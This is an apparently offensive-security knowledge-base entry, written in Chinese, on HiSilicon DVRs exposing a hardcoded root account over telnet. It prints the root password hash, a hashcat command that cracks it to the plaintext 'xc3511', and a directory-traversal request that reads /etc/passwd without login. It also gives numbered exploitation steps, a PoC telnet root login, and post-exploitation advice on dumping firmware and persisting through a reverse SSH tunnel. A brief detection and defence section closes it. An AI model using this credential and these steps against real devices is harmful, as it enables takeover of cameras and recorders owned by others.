---
id: iot-hisilicon-dvr-telnet-hardcoded-root-des-hash-xc3511
title: HiSilicon DVR Telnet(23/tcp) 硬编码 root DES 哈希 absxcfbgXtb3o：hashcat -m1500 掩码 ?l?d 六位约 2.5 分钟破出 xc3511 直登 root
type: scenario
domain: iot
path: iot
technique: hisilicon-dvr-telnet-hardcoded-root-des-hash-crack
tags:
- iot
- dvr
- hisilicon
- telnet
- hardcoded-credential
- password-cracking
- des-crypt
- hashcat
- root-shell
- firmware
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T21:44:55+08:00'
  notes: 已对照原文全文核对：/etc/passwd root:absxcfbgXtb3o 行、hashcat -m1500 掩码 ?l?d 六位 2 分 29 秒破出 xc3511、23/tcp BusyBox telnetd 不可关闭等均与原文一致；原文无受影响版本与 CVE 编号。
url: /docs/iot/iot-hisilicon-dvr-telnet-hardcoded-root-des-hash-xc3511/
draft: false
kb_aliases:
- HiSilicon DVR telnet 后门
- absxcfbgXtb3o
- xc3511
- DVR root 密码哈希破解
- BusyBox telnetd 硬编码 root
- 嵌入式设备 telnet root 默认口令
---

## 一句话结论

HiSilicon DVR 的 `/etc/passwd` 只有 root 一个用户，其经典 DES crypt 哈希 `absxcfbgXtb3o` 是硬编码后门账号的口令（不可关闭的 BusyBox telnetd，23/tcp）；按 6 位小写字母数字掩码用 `hashcat -m 1500` 约 2 分半即可破出 `xc3511`，telnet 以 root 登录直接完全控制设备（即使用户改了 Web 密码也无效）。

## 原理

- **只有 root 的密码文件**：`/etc/passwd` 中为 `root:absxcfbgXtb3o:0:0:root:/:/bin/sh`；除 root 外没有其他用户，所有内容以完全权限运行。
- **不可关闭的 Telnet 后门**：23/tcp 为 BusyBox telnetd，使用操作系统账号（不是应用凭据）；该硬编码 root 账号在无法关闭的 telnet 接口上暴露，原文判为后门。
- **弱 DES 哈希可暴力破**：`absxcfbgXtb3o` 是 Traditional DES crypt（descrypt，hashcat mode 1500）；假设口令为 6 位小写字母+数字（`?l?d`），搜索空间 36^6≈21.8 亿，单机 815.9 kH/s 下约 2 分 29 秒破出 `xc3511`。
- **多条取哈希路径**：拿到固件镜像即可直接读 `/etc/passwd`；或利用同固件 uc-httpd 目录遍历 `GET ../../etc/passwd` 未认证读取该哈希。

## 触发条件

- 目标为 HiSilicon Sofia 固件的 DVR/NVR（hi3520d 等），23/tcp 的 BusyBox telnetd 开放。
- 攻击者可连 23/tcp，或能先读到固件/`/etc/passwd`。
- 固件中 root 哈希未被更换（官方固件写死）。

## 利用步骤

1. nmap 发现 23/tcp open telnet（`BusyBox telnetd`）。
2. 取哈希：目录遍历 `GET ../../etc/passwd HTTP`（或拆固件取 `/etc/passwd`）。
3. 爆破：`hashcat -a 3 -m 1500 absxcfbgXtb3o -1 ?l?d ?1?1?1?1?1?1`，2 分多钟得 `xc3511`。
4. `telnet <ip>`，用户名 `root`、密码 `xc3511` 登录，得 root shell。
5. 后渗透：NFS 挂载后用 `cat /dev/mtdblockX` 拖固件，或起 dropbear 反向 SSH 隧道持久化。

## PoC

```
# /etc/passwd（可经 uc-httpd 目录遍历读取）
root:absxcfbgXtb3o:0:0:root:/:/bin/sh

$ hashcat -a 3 -m 1500 absxcfbgXtb3o -1 ?l?d ?1?1?1?1?1?1
absxcfbgXtb3o:xc3511

$ telnet 192.168.88.127
login: root
Password: xc3511
```

## 变体与关联

- 关联：[[iot-hisilicon-dvr-uc-httpd-directory-traversal-arbitrary-read]]（未认证取 `/etc/passwd`）、[[iot-hisilicon-dvr-sofia-hardcoded-password-i0to5wv9]]（应用层后门密码）、[[iot-hisilicon-dvr-9527-console-any-account-root-shell]]（另一条 root 入口）。
- 变体：掩码可按实际字典调整（若口令并非 6 位小写字母数字，可换字典/规则）；同类嵌入式固件可先 grep 固件中的 `root:` 行判弱哈希。

## 检测与防御

- 检测：23/tcp 暴露于非管理网段；来自外部的 telnet root 登录；固件/`/etc/passwd` 中出现哈希 `absxcfbgXtb3o`。
- 防御：关闭 telnet 服务（仅保留 SSH/管理网）、移除硬编码 root 哈希并强制改密、不在公网暴露 23/tcp；厂商无补丁则网络隔离或更换设备。
